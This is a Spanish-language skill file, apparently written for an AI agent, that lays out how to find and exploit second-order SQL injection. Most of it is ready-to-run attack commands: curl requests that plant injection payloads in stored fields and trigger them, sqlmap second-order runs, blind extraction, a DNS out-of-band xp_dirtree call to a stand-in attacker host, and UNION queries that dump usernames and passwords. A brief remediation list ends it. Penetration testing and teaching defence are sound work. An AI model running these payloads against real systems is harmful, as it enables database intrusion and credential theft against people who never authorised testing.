---
name: inyeccion-sql-de-segundo-orden
description: Detecta y explota vulnerabilidades de inyección SQL de segundo orden donde una entrada maliciosa se almacena en una base de datos y posteriormente se ejecuta en una consulta SQL insegura durante una operación diferente de la aplicación.
domain: cybersecurity
subdomain: web-application-security
tags:
- sqli-segundo-orden
- inyeccion-sql-almacenada
- inyeccion-sql
- seguridad-bases-de-datos
- seguridad-web
- inyeccion-ciega
- sqli-persistente
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1059.007
- T1505.003
- T1083
- T1055
---

# Inyección SQL de Segundo Orden

## Cuándo Usar
- Cuando las pruebas de inyección SQL de primer orden revelan una sanitización adecuada de entradas al momento del almacenamiento
- Durante pruebas de penetración de aplicaciones con contenido generado por el usuario almacenado en bases de datos
- Al probar flujos de trabajo de múltiples pasos donde los datos almacenados alimentan consultas posteriores a la base de datos
- Durante la evaluación de paneles de administración que muestran o procesan datos enviados por usuarios
- Al evaluar rutas de ejecución de procedimientos almacenados que utilizan datos guardados previamente

## Requisitos Previos
- Burp Suite Professional para seguimiento de solicitudes a través de los flujos de la aplicación
- SQLMap con soporte para inyección de segundo orden (bandera `--second-url`)
- Comprensión de los fundamentos de inyección SQL y técnicas de extracción ciega
- Dos o más funciones de la aplicación (una para almacenar datos y otra para disparar su ejecución)
- Monitoreo de mensajes de error de base de datos o conocimiento de técnicas ciegas
- Múltiples cuentas de usuario para probar datos almacenados en diferentes contextos

## Flujo de Trabajo

### Paso 1 — Identificar Puntos de Almacenamiento y Disparo
```bash
# Map the application to identify:
# 1. STORAGE POINTS: Where user input is saved to database
#    - User registration (username, email, address)
#    - Profile update forms
#    - Comment/review submission
#    - File upload metadata
#    - Order/booking details

# 2. TRIGGER POINTS: Where stored data is used in queries
#    - Admin panels displaying user data
#    - Report generation
#    - Search functionality using stored preferences
#    - Password reset using stored email
#    - Export/download features

# Register a user with SQL injection in the username
curl -X POST http://target.com/register \
  -d "username=admin'--&password=test123&email=test@test.com"
```

### Paso 2 — Inyectar Payloads mediante Puntos de Almacenamiento
```bash
# Store SQL injection payload in username during registration
curl -X POST http://target.com/register \
  -d "username=test' OR '1'='1'--&password=Test1234&email=test@test.com"

# Store injection in profile fields
curl -X POST http://target.com/api/profile \
  -H "Cookie: session=AUTH_TOKEN" \
  -d "display_name=test' UNION SELECT password FROM users WHERE username='admin'--"

# Store injection in address field
curl -X POST http://target.com/api/address \
  -H "Cookie: session=AUTH_TOKEN" \
  -d "address=123 Main St' OR 1=1--&city=Test&zip=12345"

# Store injection in comment/review
curl -X POST http://target.com/api/review \
  -H "Cookie: session=AUTH_TOKEN" \
  -d "product_id=1&review=Great product' UNION SELECT table_name FROM information_schema.tables--"
```

### Paso 3 — Disparar la Ejecución de los Payloads Almacenados
```bash
# Trigger via password change (uses stored username)
curl -X POST http://target.com/change-password \
  -H "Cookie: session=AUTH_TOKEN" \
  -d "old_password=Test1234&new_password=NewPass123"

# Trigger via admin user listing
curl -H "Cookie: session=ADMIN_TOKEN" http://target.com/admin/users

# Trigger via data export
curl -H "Cookie: session=AUTH_TOKEN" http://target.com/api/export-data

# Trigger via search using stored preferences
curl -H "Cookie: session=AUTH_TOKEN" http://target.com/api/recommendations

# Trigger via report generation
curl -H "Cookie: session=ADMIN_TOKEN" "http://target.com/admin/reports?type=user-activity"
```

### Paso 4 — Usar SQLMap para Inyección de Segundo Orden
```bash
# SQLMap with --second-url for second-order injection
# Store payload at registration, trigger at profile page
sqlmap -u "http://target.com/register" \
  --data="username=*&password=test&email=test@test.com" \
  --second-url="http://target.com/profile" \
  --cookie="session=AUTH_TOKEN" \
  --batch --dbs

# Use --second-req for complex trigger requests
sqlmap -u "http://target.com/api/update-profile" \
  --data="display_name=*" \
  --second-req=trigger_request.txt \
  --cookie="session=AUTH_TOKEN" \
  --batch --tables

# Content of trigger_request.txt:
# GET /admin/users HTTP/1.1
# Host: target.com
# Cookie: session=ADMIN_TOKEN
```

### Paso 5 — Extracción Ciega de Segundo Orden
```bash
# Boolean-based blind: Check if stored payload causes different behavior
# Store: test' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'--
curl -X POST http://target.com/api/profile \
  -H "Cookie: session=AUTH_TOKEN" \
  -d "display_name=test' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'--"

# Trigger and observe response difference
curl -H "Cookie: session=AUTH_TOKEN" http://target.com/profile

# Time-based blind second-order
# Store: test'; WAITFOR DELAY '0:0:5'--
curl -X POST http://target.com/api/profile \
  -H "Cookie: session=AUTH_TOKEN" \
  -d "display_name=test'; WAITFOR DELAY '0:0:5'--"

# Out-of-band extraction via DNS
# Store: test'; EXEC xp_dirtree '\\attacker.burpcollaborator.net\share'--
curl -X POST http://target.com/api/profile \
  -H "Cookie: session=AUTH_TOKEN" \
  -d "display_name=test'; EXEC master..xp_dirtree '\\\\attacker.burpcollaborator.net\\share'--"
```

### Paso 6 — Escalar a Compromiso Total de la Base de Datos
```bash
# Once injection is confirmed, enumerate database
# Store UNION-based payload
curl -X POST http://target.com/api/profile \
  -d "display_name=test' UNION SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()--"

# Extract credentials
curl -X POST http://target.com/api/profile \
  -d "display_name=test' UNION SELECT GROUP_CONCAT(username,0x3a,password) FROM users--"

# Trigger execution and read results
curl http://target.com/profile
```

## Conceptos Clave

| Concepto | Descripción |
|----------|-------------|
| Inyección de Segundo Orden | Payload SQL almacenado de forma segura y luego ejecutado de manera insegura en una operación posterior |
| Punto de Almacenamiento | Función de la aplicación donde la entrada maliciosa se guarda en la base de datos |
| Punto de Disparo | Función separada que recupera los datos almacenados y los usa en una consulta insegura |
| Suposición de Datos Confiables | El desarrollador asume que los datos almacenados en la base de datos son seguros y omite la parametrización |
| Cadenas de Procedimientos Almacenados | Inyección a través de procedimientos almacenados que usan datos de usuario guardados previamente |
| Ejecución Diferida | El payload puede no ejecutarse hasta horas o días después del almacenamiento inicial |
| Inyección Entre Contextos | Los datos almacenados por un usuario disparan la ejecución en el contexto de otro usuario |

## Herramientas y Sistemas

| Herramienta | Propósito |
|-------------|-----------|
| SQLMap | Inyección SQL automatizada con soporte `--second-url` para ataques de segundo orden |
| Burp Suite | Seguimiento y comparación de solicitudes entre endpoints de almacenamiento y disparo |
| OWASP ZAP | Escaneo automatizado con detección de inyecciones |
| Commix | Herramienta automatizada de inyección de comandos con soporte para técnicas de segundo orden |
| Scripts personalizados en Python | Construcción de cadenas automatizadas de explotación de almacenamiento y disparo |
| DBeaver/DataGrip | Acceso directo a base de datos para verificar payloads almacenados |

## Escenarios Comunes

1. **Ataque Basado en Nombre de Usuario** — Registrarse con un payload de inyección SQL como nombre de usuario; el payload se ejecuta cuando un administrador ve la lista de usuarios
2. **Explotación en Cambio de Contraseña** — Almacenar la inyección en el nombre de usuario; al cambiar la contraseña, la aplicación usa el nombre de usuario almacenado en una consulta `UPDATE` insegura
3. **Ataque en Generación de Informes** — Inyectar un payload en campos de datos almacenados; al disparar la generación de informes se usan esos datos en consultas agregadas
4. **Inyección Entre Usuarios** — Inyectar un payload en un campo de datos compartido (comentarios, reseñas) que se dispara cuando otro usuario o administrador procesa los datos
5. **Explotación de Función de Exportación** — Inyectar un payload en datos del perfil que se dispara durante operaciones de exportación a CSV/PDF

## Formato de Salida

```
## Second-Order SQL Injection Report
- **Target**: http://target.com
- **Storage Point**: POST /register (username field)
- **Trigger Point**: GET /admin/users (admin panel)
- **Database**: MySQL 8.0

### Attack Flow
1. Registered user with username: `admin' UNION SELECT password FROM users--`
2. Application stored username safely using parameterized INSERT
3. Admin panel retrieves usernames with unsafe string concatenation in SELECT
4. Injected SQL executes, revealing all user passwords in admin view

### Data Extracted
| Table | Columns | Records |
|-------|---------|---------|
| users | username, password, email | 150 |
| admin_tokens | token, user_id | 3 |

### Remediation
- Use parameterized queries for ALL database operations, including reads
- Never trust data retrieved from the database as safe
- Implement output encoding when displaying database content
- Apply least-privilege database permissions
- Enable SQL query logging for detecting injection attempts
```
